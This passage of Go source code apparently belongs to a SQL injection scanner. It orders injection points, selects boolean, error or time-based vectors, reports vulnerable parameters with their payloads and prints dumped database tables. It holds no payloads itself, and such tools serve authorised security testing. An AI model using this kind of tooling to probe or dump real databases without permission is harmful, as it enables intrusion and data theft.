	}
	return h
}

// orderedInjectionTypes returns injection types with custom-marker types first.
func orderedInjectionTypes(pts utils.InjectionPoints) []string {
	seen := make(map[string]bool)
	var order []string
	for _, t := range pts.CustomInjectionIn {
		if !seen[t] {
			seen[t] = true
			order = append(order, t)
		}
	}
	for _, t := range []string{"GET", "POST", "COOKIE", "HEADER"} {
		if !seen[t] {
			seen[t] = true
			order = append(order, t)
		}
	}
	return order
}

// resolveVector picks the best available vector and its type string.
func resolveVector(rs *config.RunState) (vector, vectorType string) {
	if v := rs.GetVector("boolean_vector"); v != "" {
		return v, "boolean_vector"
	}
	if v := rs.GetVector("error_vector"); v != "" {
		return v, "error_vector"
	}
	if v := rs.GetVector("time_vector"); v != "" {
		return v, "time_vector"
	}
	return "", ""
}

func printParamInfo(param request.Parameter, injType string, br detection.BasicCheckResult) {
	prefix := strings.TrimSpace(param.Type)
	if prefix == "" {
		prefix = injType
	}
	bold.Fprintf(color.Output, "[INFO] testing '%s' parameter '%s'\n", prefix, param.Key)
	if br.IsDynamic {
		yellow.Fprintln(color.Output, "[WARNING] heuristic detected dynamic page")
	}
	if br.PossibleDBMS != "" {
		cyan.Fprintf(color.Output, "[INFO] heuristic detected possible DBMS: %s\n", br.PossibleDBMS)
	}
}

func printInjectionFound(res *detection.InjectionResult) {
	green.Fprintf(color.Output, "[SUCCESS] '%s' is vulnerable\n", res.Parameter.Key)
	fmt.Fprintf(color.Output, "  Backend  : %s\n", res.Backend)
	fmt.Fprintf(color.Output, "  Technique: %s\n", res.PayloadType)
	fmt.Fprintf(color.Output, "  Title    : %s\n", res.Title)
	fmt.Fprintf(color.Output, "  Payload  : %s\n", res.Payload)
}

func printTable(database, table string, cols []string, rows []map[string]string) {
	// A UNION dump has no database qualifier to print; "'.users'" reads like a
	// bug rather than a schema-less name.
	qualified := table
	if database != "" {
		qualified = database + "." + table
	}
	cyan.Fprintf(color.Output, "\n[INFO] dumping table '%s' (%d rows)\n\n", qualified, len(rows))

	// Compute column widths
	widths := make(map[string]int, len(cols))
	for _, c := range cols {
		widths[c] = len(c)
	}
	for _, row := range rows {
		for _, c := range cols {
			if l := len(row[c]); l > widths[c] {
				widths[c] = l
			}
		}
	}

	sep := "+"
	for _, c := range cols {
		sep += strings.Repeat("-", widths[c]+2) + "+"
	}
	fmt.Fprintln(color.Output, sep)

	hdr := "|"
	for _, c := range cols {
		hdr += fmt.Sprintf(" %-*s |", widths[c], c)
	}
	bold.Fprintln(color.Output, hdr)
	fmt.Fprintln(color.Output, sep)

	for _, row := range rows {
		line := "|"
		for _, c := range cols {
			line += fmt.Sprintf(" %-*s |", widths[c], row[c])
		}
		fmt.Fprintln(color.Output, line)
	}
	fmt.Fprintln(color.Output, sep)
}
